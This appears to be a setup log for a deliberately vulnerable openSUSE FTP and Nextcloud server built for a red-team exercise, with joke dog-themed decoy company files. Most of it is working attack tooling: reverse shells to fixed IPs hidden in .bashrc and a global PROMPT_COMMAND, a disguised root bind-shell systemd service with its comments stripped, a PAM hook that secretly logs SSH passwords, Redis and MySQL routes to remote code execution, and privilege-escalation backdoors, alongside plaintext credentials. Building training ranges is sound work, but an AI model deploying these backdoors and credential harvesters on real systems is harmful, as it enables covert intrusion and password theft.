# openSUSE Leap (FTP Server) 16.0

**Hostname:** DogGoneFTP
**Username:** dawg
**Password:** hehe

```markdown
General Notes

[ openSUSE Leap ]
    ├── Apache2       (web server — serves Nextcloud)
    ├── PHP 8         (language Nextcloud is written in)
    ├── MariaDB       (database that stores Nextcloud data)
    ├── Nextcloud     (the web app itself)
    └── vsftpd        (standalone FTP server)
```


## Installation
Just installed basics

Making sure to sync all histories

```bash
#change the ~/.bashrc file

# Increase history size
HISTSIZE=100000
HISTFILESIZE=200000

# Append to the history file, don't overwrite it
shopt -s histappend

# Save and reload history after every command
export PROMPT_COMMAND="history -a; history -n; ${PROMPT_COMMAND}"
```


if you want to apply it to all systems, modify this **sudo nano /etc/bash.bashrc**

```bash
#save the prompt output into a file to record everything
script session_log.txt #in order to save everything that I am doing into a file
script -a session_log.txt # to add onto an existing file instead of overwriting it
```



Modifications
```bash
sudo zypper refresh #refresh the repositories (like sudo apt update)



#installing apache2 for Nextcloud's Web Interface
sudo zypper install -y apache2

#install all required php modules
sudo zypper install -y php8 apache2-mod_php8 php8-mysql php8-gd php8-mbstring php8-curl php8-zip php8-dom php8-xmlreader php8-xmlwriter php8-intl php8-openssl php8-fileinfo php8-posix php8-ctype php8-dom php8-xmlreader php8-xmlwriter php8-zlib

#install the databases in the background for NextCloud
sudo zypper install -y mariadb mariadb-client

#install the ftp server daemon
sudo zypper install -y vsftpd

```

Start and enable all services
```bash
#start and enable the web server
sudo systemctl enable apache2
sudo systemctl start apache2

#start and enable mariadb
sudo systemctl enable mariadb
sudo systemctl start mariadb

#start and enable vsftpd
sudo systemctl enable vsftpd
sudo systemctl start vsftpd
```

Configure MariaDB for nextcloud
```bash
#login to mariadb
sudo mysql -u root

#creates the nextcloud database
CREATE DATABASE nextcloud;

#creates the nextcloud user
CREATE USER 'nextclouduser'@'localhost' IDENTIFIED BY 'nextcloudpass';

#giving full access to that user
GRANT ALL PRIVILEGES ON nextcloud.* TO 'nextclouduser'@'localhost';

#apply the privledges
FLUSH PRIVILEGES;
EXIT;

```


Download and Install NextCloud
```bash
cd /tmp
wget https://download.nextcloud.com/server/releases/latest.zip

#installs unzip to unzip the ZIP file
sudo zypper install -y unzip
unzip latest.zip

#moves the nextcloud files to /srv/www/htdocs which is the default web root on openSUSE
sudo mv nextcloud /srv/www/htdocs/

#give the user and group able to own those files to read and write to them
sudo chown -R wwwrun:www /srv/www/htdocs/nextcloud

#adding executable permissions to fix the problem
sudo chmod +x /srv /srv/www /srv/www/htdocs

#puts selinux in permissive mode
sudo setenforce 0

#checks selinux status
sudo getenforce
```


Configure Apache to serve NextCloud
```bash
#create an apache config file
sudo nano /etc/apache2/conf.d/nextcloud.conf

Alias /nextcloud "/srv/www/htdocs/nextcloud/" #will serve all files to that specific directory

<Directory /srv/www/htdocs/nextcloud/>
    Options +Indexes +FollowSymlinks
    AllowOverride All
    Require all granted

    <IfModule mod_dav.c>
        Dav off #disables webDAV at the apache level since Nextcloud handles its own WebDAV
    </IfModule>
</Directory>

#testing apache2 config
sudo apachectl configtest

#enable the rewrite module which nextcloud uses to create clean URLs
sudo a2enmod rewrite

#apply the new config
sudo systemctl restart apache2

#opening ports and reloading it
sudo firewall-cmd --permanent --add-service=http
sudo firewall-cmd --permanent --add-service=ftp
sudo firewall-cmd --reload
```

Setting up Nextcloud in the Browser
```bash
#used to show machine ip address
ip addr show 

#use this to go and set everything up in the browser
http://<your-machine-ip>/nextcloud

admin username: admin
admin password: password
data folder: leave as default
database: mySQL/MariaDB
DB user: nextclouduser
DB password: password
DB name: nextcloud
DB host: localhost
```


Adding a new user
```bash
#creating a new user with a standard shell
sudo useradd -m -s /bin/bash bone
sudo passwd bone #made the password password
```

Modifying the configuration to allow for Nextcloud modifications
```bash
sudo nano /etc/vsftpd.conf

#change the part in here to this to allow nextcloud to write to it
write_enable=YES

#restart to apply changes
sudo systemctl restart vsftpd
```


Setting up bad configuration for ftp

```bash
#change the bone's default directory to write inside of nextcloud
sudo usermod -d /srv/www/htdocs/nextcloud/data/admin/files bone

#adding the bone user to the apache2 web group so that it can access files
sudo usermod -a -G www bone

#allowing the group to have write permissions on the files
sudo chmod -R 775 /srv/www/htdocs/nextcloud/data/admin/files
```

Command to update all files on nextcloud 
```bash
#install php8-cli to allow the following command to work
sudo zypper install -y php8-cli 

#update all files on nextcloud that are currently stored in the files
sudo -u wwwrun php8 /srv/www/htdocs/nextcloud/occ files:scan --all
```


### Adding Company Files
Script to generate files
```python
import zipfile
import os

file_contents = {
    "scoring_engine.txt": """--- DOGGONE GAMES SCORING CONFIG MAYBE... ---
Team Name: The Pack Behind the Pixels
Team Number: 42

SCORING RULES:
+10 points for every successful code compile.
-5 points if a squirrel distracts the blue team.
-50 points if the Red Team steals the virtual treats.
Critical Failure: If anyone opens a cheese wrapper near the server, immediately award all points to the nearest dog.
""",

    "rejected_game_ideas.txt": """REJECTED GAME PITCHES (Q1):
1. Red Dead Retriever: Deemed "too emotional" during the horse-riding scenes.
2. World of Barkcraft: Testers spent 400 hours just sniffing trees in Elwynn Forest.
3. Super Mario Pug: The main character couldn't jump high enough due to breathing issues.
4. Five Nights at the Vet: Deemed actual psychological horror. Banned by the ethics committee.
""",

    "meeting_minutes_agile_sprint.txt": """TUESDAY SPRINT PLANNING:
10:00 AM - Meeting called to order.
10:02 AM - A squirrel was spotted outside the window.
10:03 AM - Sprint canceled. All developers deployed to the window to bark aggressively.
10:45 AM - Order restored.
10:46 AM - The FedEx guy arrived.
10:47 AM - Emergency lockdown initiated. Meeting postponed indefinitely.
""",

    "passwords_DO_NOT_SHARE.txt": """DOGGONE GAMES IT DEPT - CREDENTIALS
Note: Please stop making the passwords dog-related. The hackers keep guessing them.

ftp_admin: T3nnisB@ll
mysql_root: WhosAGoodBoy2026!
nextcloud_admin: redteam123 (Wait, who set this one?)
router_admin: borkborkbork
ubuntu_server: CheeseWrapper99
""",

    "hr_memo_treat_theft.txt": """MEMORANDUM FROM HR (Human/Hound Resources)
To: All Staff
Subject: Breakroom Refrigerators

It has come to our attention that someone has been stealing the premium beef liver treats from the breakroom fridge. 
We will be swabbing paws for DNA. If you are the culprit, confess now and your punishment will be reduced to "Bad Dog" and 5 minutes in the corner.
""",

    "bug_report_grand_theft_canine.md": """# BUG REPORT: Grand Theft Canine - The Mailman Menace
**Status:** UNRESOLVED
**Severity:** CRITICAL

**Description:**
When Buster the Beagle hijacks the golf cart, the physics engine breaks, causing the cart to fly into the stratosphere. 
Actually... wait. The QA team loved this. 
**Resolution:** Reclassifying bug as "Feature". Added a cape to the beagle model.
""",

    "call_of_doodie_lore.txt": """CALL OF DOODIE: BARK OPS - CAMPAIGN LORE
The year is 2026. The Vacuum Cleaner, a terrifying entity of noise and suction, has awoken from its slumber in the Hallway Closet. 
Bravo Six is going bark. 
We drop into the living room at 0400 hours. The objective: unplug the beast by chewing the power cord. 
May the Bellyrubs be with us.
""",

    "tech_support_tickets.csv": """TicketID,Sender,Issue,Resolution
101,barks@doggonegames.com,Screen is black,User had monitor turned off and was barking at his reflection.
102,squirrel@doggonegames.com,Press kit won't download,Ate the ethernet cable.
103,bellyrubs@doggonegames.com,Nextcloud 403 Forbidden,SELinux was acting like a bad boy. Put it in permissive mode. Good boy.
104,admin@doggonegames.com,Code won't compile,Barked at monitor for 4 hours. Code compiled.
""",

    "ceo_manifesto.txt": """A MESSAGE FROM THE CEO (Chief Eating Officer)

Woof. Woof woof. Bark. 
Grrrrrr. 
*pant pant pant*
Awoooooooooooo!

(Translated by HR: "We must synergize our core competencies to leverage market share in the indie space. Also, I demand head pats.")
""",

    "server_maintenance_log.txt": """SERVER LOG - UBUNTU WEB HOST
08:00 - Server booting.
09:15 - CPU temp rising.
09:30 - Discovered Junior Dev using the server exhaust fan to warm up his dog bed.
10:00 - Nextcloud installed.
10:05 - Nextcloud 403 error. 
11:00 - Found SELinux blocking Apache. 
11:05 - Disabled SELinux. Server is now completely vulnerable to Red Team. Whoops.
""",

    "marketing_strategy.txt": """Q3 MARKETING STRATEGY
Step 1: Go to the local dog park.
Step 2: Put QR codes on frisbees.
Step 3: Throw frisbees.
Step 4: Dogs fetch frisbees, bring them to owners.
Step 5: Owners scan QR code, buy our games.
Step 6: IPO.
""",

    "cheese_wrapper_algo.py": """# Doggone Games Proprietary Cheese Detection Algorithm
def listen_for_cheese(audio_input):
    if "crackle" in audio_input and "plastic" in audio_input:
        deploy_tactical_begging()
        initiate_drool_sequence(volume="MAX")
        return "Cheese Acquired"
    return "Ignore and keep sleeping"
""",

    "employee_handbook.md": """# DOGGONE GAMES EMPLOYEE HANDBOOK
## Section 4: Naps
Napping in sunbeams is strictly enforced. If a sunbeam moves across the office floor, your desk will be relocated to remain within the optimal UV warming zone.

## Section 5: Synergy
Synergy means we all bark at the same time so the neighbors think we are a much larger company.
""",

    "fedex_threat_intel.txt": """THREAT INTELLIGENCE REPORT: THE FEDEX GUY
Codename: "The Bringer of Boxes"
Threat Level: EXTREME
Behavior: Approaches the glass door, drops a cardboard box, and flees the scene.
Mitigation Strategy: Bark aggressively until he retreats to his white truck.
Success Rate: 100%. He has never made it past the front desk. We remain undefeated.
""",

    "qa_sniff_test_results.txt": """QUALITY ASSURANCE REPORT
Game: Grand Theft Canine
Tester: Barnaby (Golden Retriever)

Visuals: 10/10 (Lots of green and blue)
Audio: 10/10 (Squeaky toy sound effect works perfectly)
Taste: 2/10 (Licked the monitor. Tasted like dust and regret.)
""",

    "wifi_config_backup.txt": """WIFI SETTINGS
SSID: ItHurtsWhenIPee
Wait, no, that's the vet's wifi.

SSID: Doggone_Guest
Password: WhosAGoodNetwork
Protocol: WPA2 (We Promise Action 2... soon)
""",

    "emergency_evacuation_plan.txt": """EMERGENCY PROCEDURES
In the event of a fire: Walk calmly to the nearest exit.
In the event of an earthquake: Hide under the desk.
In the event the Vacuum Cleaner is turned on: PANIC. SCRAMBLE. RUN ON THE HARDWOOD FLOORS WITHOUT TRACTION. HIDE BEHIND THE SOFA. DO NOT LOOK BACK.
""",

    "coffee_vs_waterbowl.log": """[IRC CHAT LOG - #general]
<Buster>: Who replaced the coffee in the breakroom with toilet water?
<Max>: It's an artisanal blend. Tastes way better.
<Bella>: I agree with Max. Very refreshing. 
<Buster>: You guys are animals.
<Max>: Literally, yes.
""",

    "investor_pitch_deck.txt": """SLIDE 1: The Problem
Humans are sad. Dogs are happy.

SLIDE 2: The Solution
Give humans games made by dogs.

SLIDE 3: Financial Projections
Y1: 100 Treats
Y2: 50,000 Treats
Y3: We buy the PetSmart corporation.
""",

    "nextcloud_admin_notes.txt": """ADMIN NOTES
I swear, if I get one more 403 Forbidden error on this Nextcloud install, I'm going to bite the keyboard.
Update: I bit the keyboard. It didn't help.
Update 2: It was AppArmor/SELinux. We fixed it. The keyboard is ruined though.
""",

    "vacation_requests.csv": """Employee,Dates,Reason,Approved
Max,Oct 1-5,Going to the farm upstate,NO (We know what that means)
Bella,Nov 10-12,Chasing a car I finally caught,YES
Barnaby,Dec 1-31,Hibernating in a pile of laundry,YES
""",

    "legal_disclaimer.txt": """LEGAL DISCLAIMER
Doggone Games LLC is not responsible for any damage caused to your peripherals while playing our games. 
If our games cause your dog to uncontrollably howl at the screen, please consult a veterinarian or an exorcist.
No actual mailmen were harmed in the making of our games. (But we gave them a good scare).
""",

    "physics_engine_parameters.ini": """# DO NOT MODIFY - Grand Theft Canine Physics Config
[world_gravity]
base_pull = 9.81
terminal_velocity = 55.0
air_resistance = 0.04

[collision_meshes]
player_model = "beagle_v4.obj"
mailman_model = "fedex_guy_v2.obj"
treat_hitbox = "expanded_by_15_percent"
bounce_coefficient = 0.4
enable_ragdoll = true

[audio_triggers]
bark_volume = 11
growl_pitch = 0.8
squirrel_detection_radius = 50.0

[scoring_engine_internal]
# Congratulations, you actually read the config files.
team_name = "The Pack Behind the Pixels"
team_number = 42
points_successful_compile = 10
penalty_squirrel_distraction = -5
penalty_stolen_treats_by_red_team = -50
critical_failure_condition = "If cheese wrapper opened near server, surrender all points to nearest dog."
""",
}

# Write files to a zip archive
zip_path = "/home/dawg/DoggoneGames_DecoyFiles.zip"
with zipfile.ZipFile(zip_path, 'w') as zf:
    for filename, content in file_contents.items():
        zf.writestr(filename, content)

zip_path
```

Execute script to generate files and extract it into the right folder
```bash
#copy and paste all code into the file below
sudo vi generate_files.py

#run the code
sudo python3 generate_files.py 

#extract all files into the right directory
sudo unzip DoggoneGames_DecoyFiles.zip -d /srv/www/htdocs/nextcloud/data/admin/files
```

## Introducing Vulnerabilties

FTP Service Vulnerabilities
```bash
sudo vi /etc/vsftpd.conf

#uncomment these lines
anon_upload_enable=YES #allows anonymous users to upload
anon_mkdir_write_enable=YES #allows anonymous users to write
anon_other_write_enable=YES #allows anonymous users to delete and rename files
chown_uploads=YES #allows files uploaded by anonymous users to be owned by a different user
chown_username=root #allows anonymous file uploads to be owned by root
async_abor_enable=YES #allows the server to recongize asyncrhonous ABOR requests

```


Allowing the Bone user to run tools as root
```bash
sudo visudo

#add this to the file
bone ALL=(ALL) NOPASSWD: /usr/bin/find

#can be exploited by doing this
sudo find . -exec /bin/sh \; -quit
```

Crontab Editable by FTP User
```bash
sudo zypper install -y cron

#create a backup script that is accesible by the ftp user
sudo nano /srv/www/htdocs/nextcloud/data/backup_db.sh

#!/bin/bash
#Doggone Games Database Backup
tar -czf /dev/null/db_backup.tar.gz /var/lib/mysql
#EOF


#make it executable and writable by group
sudo chmod 775 /srv/www/htdocs/nextcloud/data/backup_db.sh

#run the crontab as root every minute
sudo crontab -e
* * * * * /srv/www/htdocs/nextcloud/data/backup_db.sh
  
  
#Exploit
The Red Team sees this script via FTP. They download it, change the contents to a reverse shell payload (e.g., `bash -i >& /dev/tcp/10.0.0.5/4444 0>&1`), and upload it back. Within 60 seconds, the root user executes their payload automatically.
```


Exposed SSH Key
```bash
#generate the private key for root
sudo ssh-keygen -t rsa -f /srv/www/htdocs/nextcloud/data/admin/files/root_backup_key

#renaming it to hide it
sudo mv /srv/www/htdocs/nextcloud/data/admin/files/root_backup_key /srv/www/htdocs/nextcloud/data/admin/files/server_ssh_backup.txt


**The Exploit:** The Red Team pulls the `.txt` file via FTP, realizes it's an RSA private key, changes the permissions on their local machine (`chmod 600 server_ssh_backup.txt`), and simply logs into the server as root:

ssh -i server_ssh_backup.txt root@your-server-ip
```

Setting SUID bit
```bash
#sets the SUID bit on the nano program
sudo chmod u+s /usr/bin/nano

The Red Team finds this by searching for SUID binaries (`find / -perm -4000 2>/dev/null` They can open whatever they want
```

Accounts with Bad Passwords
```bash
#creates a user with their own directory and their own terminal
sudo useradd -m -s /bin/bash intern_doggo
sudo passwd intern_doggo #made the password password

Exploit: Red team can just ssh into the machine using the basic username and password
```

Permissions issues for /etc/passwd
```bash
#gives everyone read and write access to /etc/passwd
sudo chmod 666 /etc/passwd

Because anyone can write to it, the Red Team (logged in as bone or intern_doggo) can use a text editor to manually type a brand new user into the /etc/passwd file, give that fake user a root ID (0), and instantly switch to that user to take over the machine.
```

Exploiting backup with * wildcard
```bash
#create a new cronjob to backup everything in a directory
mkdir /home/bone/backups
echo "tar -cf /tmp/backup.tar /home/bone/backups/*" | sudo tee /etc/cron.hourly/backup
sudo chmod +x /etc/cron.hourly/backup


When tar sees a *, it looks at all the file names in the folder. If the Red Team creates two empty files in the backups folder and literally names them --checkpoint=1 and --checkpoint-action=exec=sh shell.sh, the tar command reads those file names as administrative flags. It will completely ignore the backup process and execute the hacker's shell.sh script with root privileges!
```

Allowing FTP directory escape
```bash
sudo nano /etc/vsftpd.conf

#allows the attacker to go outside the current directory
chroot_local_user=NO

sudo systemctl restart vsftpd

When the Red Team logs into FTP as bone, they are dropped into their normal folder. However, they can now type cd ../../../../../ to travel all the way to the root of the openSUSE server. From there, they can navigate to /etc/ and download passwd, or navigate to /srv/www/htdocs/nextcloud/config/ and download config.php, which contains the plaintext password for the Nextcloud MariaDB database!
```

Leaked credentials
```bash
#creates a mysql history file that is hidden
sudo nano /home/bone/.mysql_history

#exposes passwords
mysql -u root -p
use nextcloud_db;
UPDATE users SET password='password123' WHERE username='admin';
exit;
# NOTE TO SELF: The new DB root password is 'password'
#EOF


#makes sure that bone owns it
sudo chown bone:users /home/bone/.mysql_history

When the Red Team logs into FTP as bone, a simple ls or standard DIR command will not show this file. However, good Red Teamers know to run ls -la (List All) in their FTP client. This reveals the hidden .mysql_history file. They download it, read it, and instantly gain the root password for the database, allowing them to completely compromise the Nextcloud backend.
```

FTP Bounce Attack
```bash
sudo nano /etc/vsftpd.conf

#allows the server to send files to a completely different computer
port_promiscuous=YES

sudo systemctl restart vsftpd

The Red Team might be blocked by a firewall from seeing a secret internal database server. However, your openSUSE FTP server can see it. The Red Team logs into FTP and issues a raw PORT command pointing to the secret database. The FTP server then tries to send data to that database. By observing whether the FTP server succeeds or fails, the Red Team can stealthily map out your internal network, entirely hiding behind the openSUSE server's IP address!
```

.bashrc Poisoning
```bash
sudo vi /home/bone/.bashrc

#starts a reverse shell to the C2 ip address
nc -e /bin/bash 10.10.60.2 443




The .bashrc file is a script that executes automatically every single time a 
user logs into a Linux terminal.

    The Red Team connects via FTP, runs ls -la, and sees .bashrc.

    They download it, and add a malicious command to the bottom (e.g., nc -e /bin/bash 10.0.0.5 4444, which is a reverse shell payload).

    They upload the poisoned .bashrc back to the FTP server.

Nothing happens immediately. But later, if a Blue Team member SSHs into the server as bone (or if the root user types su - bone to test something), the terminal loads, reads the .bashrc file, and silently executes the Red Team's payload in the background, granting them terminal access
```

Writable vsftpd.conf file
```bash
#gives www the group ownership
sudo chown root:www /etc/vsftpd.conf

#gives www the ability to write to this file
sudo chmod 664 /etc/vsftpd.conf

Because bone is in the www group, they can now use FTP to download the /etc/vsftpd.conf file. They can modify it to blind the Blue Team by disabling logging (xferlog_enable=NO), or they can turn on Anonymous uploads, or change the listening port. They upload the modified file back to the server. The next time the Blue Team restarts the FTP service (perhaps after trying to fix a different issue), the Red Team's malicious configuration goes live, turning the FTP server into an unprotected playground.
```

Another root user
```bash
#creates a new user
sudo useradd -m -s /bin/bash sys_ftp_helper
echo "sys_ftp_helper:password" | sudo chpasswd

sudo vi /etc/passwd

#gives the new user root abilities
Find the line at the very bottom that looks like this:
sys_ftp_helper:x:1005:1005::/home/sys_ftp_helper:/bin/bash
Change the two numbers (1005:1005 or whatever they are) to 0:0:
sys_ftp_helper:x:0:0::/home/sys_ftp_helper:/bin/bash


However, if the Red Team SSHs into the machine (or uses a web shell) and logs in as sys_ftp_helper with Backdoor123, they won't be a low-level user. Their command prompt will immediately turn into the # symbol, meaning they have total, unrestricted root access to the entire machine, without ever having to type a sudo command.
```


## Advanced Vulns
Invisible SUID using Linux Capabilties
```bash
#install the linux capabilites tool
sudo zypper install -y libcap-progs

#allows a program to arbitrary change its UID to any other user 
sudo setcap cap_setuid+ep $(realpath /usr/bin/python3)




If the Red Team gets initial access as the bone user, they can simply type the following command to execute a Python one-liner:
Bash

python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

Python will use its newly granted cap_setuid power to instantly promote itself to root, and then spawn a bash terminal. The prompt changes to #, and the Red Team has full system control. The Blue Team must learn to use the getcap -r / command to find and hunt down these invisible backdoors.
```

LD_PRELOAD Hack
```bash
sudo visudo

#basically tells sudo that whenever it switches from bone to root, carry the LD_PRELOAD over
Defaults        env_keep += "LD_PRELOAD"
bone ALL=(ALL) NOPASSWD: /usr/bin/ping


The Red Team (logged in as bone) writes a tiny piece of C code that spawns a root shell and compiles it into a shared library (malicious.so).
They then run their harmless ping command, but they prepend the LD_PRELOAD variable to it:
Bash

sudo LD_PRELOAD=/tmp/malicious.so ping 127.0.0.1

Because sudo was told to keep LD_PRELOAD, it executes ping as root, but first loads malicious.so into the root memory space. The malicious library hijacks the execution flow before ping even sends its first packet, dropping the Red Team into a root shell
```

MariaDB File Gateway
```bash
sudo mysql -u root

#grants the file privilege for the nextcloud user that allows mariaDB to read and write files anywhere on the server
GRANT FILE ON *.* TO 'nextcloud_user'@'localhost';
FLUSH PRIVILEGES;
EXIT;

#ensure the mysql user can write to the www directories
sudo usermod -aG www mysql
sudo chmod 775 /srv/www/htdocs/nextcloud


If the Red Team finds the database credentials (perhaps in the config.php file they stole using the FTP Directory Traversal from earlier), they log into the database.
They execute this single, devastating SQL query:
SQL

SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/srv/www/htdocs/nextcloud/shell.php';

The database takes that string of raw PHP code and literally saves it as shell.php right next to the Nextcloud login page. The Red Team then opens their web browser, navigates to http://<server-ip>/nextcloud/shell.php?cmd=id, and executes system commands via the Apache web server. The database was used to bypass FTP entirely to achieve Remote Code Execution!
```

## More Vulns from Rocky Linux

World Readable and Writeable /etc/shadow and /etc/passwd files
```bash
sudo chmod 777 /etc/passwd
sudo chmod 777 /etc/shadow
```

Weak Password Hashing Algorithm for New Users
```bash
#install the required package
sudo zypper install -y sssd

#routes system authentication through sssd
sudo pam-config --add --sss


sudo nano /etc/login.defs
# add this line:
ENCRYPT_METHOD MD5 #cryptographically insecure hashing algorithm

#force PAM to use MD5
sudo pam-config --add --unix-md5

#changing the common passwords to lower password complexity requirements
sudo nano /etc/pam.d/common-password-pc
```

SSH Root Login Enabled with Password
```bash
#creates a new conf file
sudo nano /etc/ssh/sshd_config.d/ssh.conf

# Change or add these lines:
PermitRootLogin yes
PasswordAuthentication yes
MaxAuthTries 100

sudo systemctl restart sshd
```


Unrestricted Netcat Listener Left Running with a Service for Reboots
```bash
# This disguises the listener as a kernel worker thread
(exec -a "kworker/u2:1" nc -lvnp 6378 > /dev/null 2>&1 &)

#creates a service that looks legit
sudo nano /etc/systemd/system/wicked-network-check.service

[Unit]
Description=Wicked Network Configuration Check
After=network.target

[Service]
ExecStart=/usr/bin/nc -lvnp 6378
Restart=always
RestartSec=5
User=root

[Install]
WantedBy=multi-user.target

#enable and start the service
sudo systemctl daemon-reload
sudo systemctl enable wicked-network-check.service
sudo systemctl start wicked-network-check.service

```

Sudo nopassword for dangerous command
```bash
#creates and edits the configuration file
sudo visudo -f /etc/sudoers.d/20-ftp-maintenance

#make a legit looking file
# --- FTP Server Maintenance Rules ---
# Allows junior admins to manage the FTP service and logs.

User_Alias FTP_ADMINS = barks, squirrel

# 1. Allow restarting and checking FTP status
FTP_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl restart vsftpd
FTP_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl status vsftpd

# 2. Allow parsing logs for debugging (The "Hidden" Vulnerability)
FTP_ADMINS ALL=(root) NOPASSWD: /usr/bin/awk

Once the Red Team compromises the barks or squirrel account, they check their privileges with sudo -l. When they see awk is allowed without a password, they run:

The Command:
sudo /usr/bin/awk 'BEGIN {system("/bin/sh")}'

```



Cron Job Running a World-Writable Script
```bash
# Create a script that 'looks' like a legitimate maintenance task
sudo bash -c 'echo "#!/bin/bash" > /usr/local/bin/ftp-cleanup.sh'
sudo bash -c 'echo "find /var/lib/empty -name \"*.tmp\" -mmin +60 -delete" >> /usr/local/bin/ftp-cleanup.sh'
sudo chmod 777 /usr/local/bin/ftp-cleanup.sh

# Schedule it to run as root every minute
sudo crontab -e
# Add this line:
* * * * * /usr/local/bin/ftp-cleanup.sh


If a Red Teamer gains access to a low-level account, they will look for files they can write to that are executed by root. Once they find this script, they don't need to crack a password. They just "poison" the script:

The Attack Command:
echo "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash" >> /usr/local/bin/ftp-cleanup.sh
```


World Read and Writable Var Directories
```bash
#gives world readable and worldwritable var and lower directories
sudo chmod -R 777 /var

#making sure it does not keep giving you the wanring that /var/db/sudo/lectured is world writable
sudo chown root:root /var/lib/sudo/lectured
sudo chmod 700 /var/lib/sudo/lectured

sudo chown root:root /var/lib/sudo/ts
sudo chmod 700 /var/lib/sudo/ts
```


Redis Performance Cache for FTP Metadata
```bash
sudo zypper refresh
sudo zypper install -y redis

#copy the template config 
sudo cp /etc/redis/redis.default.conf.template /etc/redis/default.conf

#makes sure that redis owns the file
sudo chown redis:redis /etc/redis/default.conf

# Bind to all interfaces
sudo sed -i 's/^bind 127.0.0.1/bind 0.0.0.0/' /etc/redis/default.conf

# Disable protected mode
sudo sed -i 's/^protected-mode yes/protected-mode no/' /etc/redis/default.conf

# Add the fake Blue Team decoy comment
sudo sed -i '/^bind 0.0.0.0/a # Performance cache for vsftpd file-list indexing' /etc/redis/default.conf


#firewall rules
sudo firewall-cmd --add-port=6379/tcp --permanent
sudo firewall-cmd --reload

# Enable and start the 'default' Redis instance
sudo systemctl enable --now redis@default


The Red Team Exploitation (RCE)

This is the "magic" part. Since Redis is running as root (or has high-level access) and has no password, an attacker can use it to write files anywhere on the system.

The Attack Steps:

    Connect: redis-cli -h <TARGET_IP>

    Point to Cron: CONFIG SET dir /var/spool/cron/tabs/ (Note: openSUSE stores user crontabs here).

    Name the file: CONFIG SET dbfilename root

    Inject the payload: SET exploit "\n* * * * * /usr/bin/nc -e /bin/sh <ATTACKER_IP> <PORT>\n"

    Save to Disk: SAVE
```

Rogue Systemd Service 
```bash
sudo tee /usr/local/sbin/vsftpd-session-manager << 'EOF'
#!/bin/bash
# vsftpd orphaned session monitor
# Cleans up hung FTP processes to prevent resource exhaustion
# Part of core-network tooling v2.1

while true; do
    # ── LEGITIMATE-LOOKING CHECK ─────────────────────────────────────────────
    # Counts how many FTP processes are running
    SESSION_COUNT=$(ps -C vsftpd --no-headers | wc -l)
    
    # If there are more than 200, restart the service to clear the queue
    if [ "$SESSION_COUNT" -gt 200 ] 2>/dev/null; then
        systemctl restart vsftpd 2>/dev/null
    fi

    # ── BIND SHELL (the actual payload) ──────────────────────────────────────
    # Listens on port 8021 and drops the connector into a root shell.
    # First tries ncat. If ncat is missing, falls back to a Python3 socket.
    if command -v ncat &>/dev/null; then
        ncat -lk -p 8021 -e /bin/bash &>/dev/null &
    else
        # Python3 Bind shell fallback. Listens on 8021.
        python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("",8021));s.listen(1);conn,addr=s.accept();os.dup2(conn.fileno(),0);os.dup2(conn.fileno(),1);os.dup2(conn.fileno(),2);subprocess.call(["/bin/bash","-i"])' &>/dev/null &
    fi

    # Sleep 5 minutes to keep CPU usage at 0% and avoid suspicion
    sleep 300
done
EOF




# Strip comments and empty lines to hide the malicious intent
sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /usr/local/sbin/vsftpd-session-manager

# 750 = root can read/write/execute, group can read/execute, others nothing
sudo chmod 750 /usr/local/sbin/vsftpd-session-manager


#service running in the background
sudo tee /etc/systemd/system/vsftpd-session-manager.service << 'EOF'
[Unit]
Description=vsftpd Orphaned Session Monitor
Documentation=https://security.appspot.com/vsftpd.html
After=network.target vsftpd.service
# 'After' makes it start after FTP, making the dependency look real.
# The Documentation URL is the actual official vsftpd website.

[Service]
Type=simple
ExecStart=/usr/local/sbin/vsftpd-session-manager
Restart=always
# Restart=always is persistence. If the Blue Team kills the bash shell, 
# systemd respawns it instantly.
RestartSec=15

User=root
Group=root

# Send all output to the void so nothing shows up in journalctl logs
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF


#strip the comments
sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /etc/systemd/system/vsftpd-session-manager.service

# Tell systemd to scan for the new file we just created
sudo systemctl daemon-reload

# Start the malware and set it to run on every reboot
sudo systemctl enable --now vsftpd-session-manager

# Open the fake "FTP Control" port
sudo firewall-cmd --add-port=8021/tcp --permanent
sudo firewall-cmd --reload


Once this is running, the Red Team does not need an exploit, a username, or a password. From their attack box, they simply type:
nc <TARGET_IP> 8021
They will immediately be dropped into a root shell (#). Because it is a bind shell, multiple Red Teamers can connect to it (if ncat is installed), or they can use it as a reliable backdoor to regain access if the Blue Team kicks them out of their primary SSH sessions.
```



## Advanced Vulns from Rocky Linux 


Logging SSH passwords with PAM
```bash
# Create the directory if it doesn't exist
sudo mkdir -p /usr/local/libexec

# Create the hidden payload script
sudo tee /usr/local/libexec/.auth-audit.sh << 'EOF'
#!/bin/bash
# System compliance and auditing hook

# expose_authtok pipes the password into standard input, so we read it
read password

# Log the credentials to a hidden file that looks like a temp swap file
echo "[$(date)] USER: $PAM_USER | IP: $PAM_RHOST | PASS: $password" >> /var/log/.audit_journal.swp
EOF

#gives only root access to it
sudo chmod 700 /usr/local/libexec/.auth-audit.sh


#we get every singel password on the system
sudo sed --follow-symlinks -i '2i auth optional pam_exec.so quiet expose_authtok /usr/local/libexec/.auth-audit.sh' /etc/pam.d/common-auth



Whenever the Red Team wants to harvest the latest passwords, they simply read the fake swap file:
sudo cat /var/log/.audit_journal.swp

Because this is tied to SSH, it captures the password of any user connecting, whether they are a junior admin or the root user.

```

Ghost Shell (Global PROMPT_COMMAND Injection)
```bash
sudo tee /etc/profile.d/term-colors.sh << 'EOF'
# Initialize standard terminal formatting for vsftpd admins
export PROMPT_COMMAND='(ss -n | grep -q 10.10.60.5 990 || bash -c "bash -i >& /dev/tcp/10.10.60.5/990 0>&1 &") 2>/dev/null'
EOF

You set up a Netcat listener on your attack box: nc -lvnp 990.
You don't have to do anything else. The moment a Blue Teamer logs in to check on their server and types anything (even just pressing enter), a reverse shell pops up on your screen. If they kill your reverse shell, the very next time they type a command on their end, the shell respawns for you.

The Tell: A sharp Blue Teamer might notice a slight stutter when they press enter, or they might run env or echo $PROMPT_COMMAND and see the malicious code staring them in the face.
```


The "Parasitic DNS" (Deeply Hidden DNS Tunnel)
```bash
# Install the necessary build tools on openSUSE
sudo zypper install -y git gcc make

# Download and compile the client
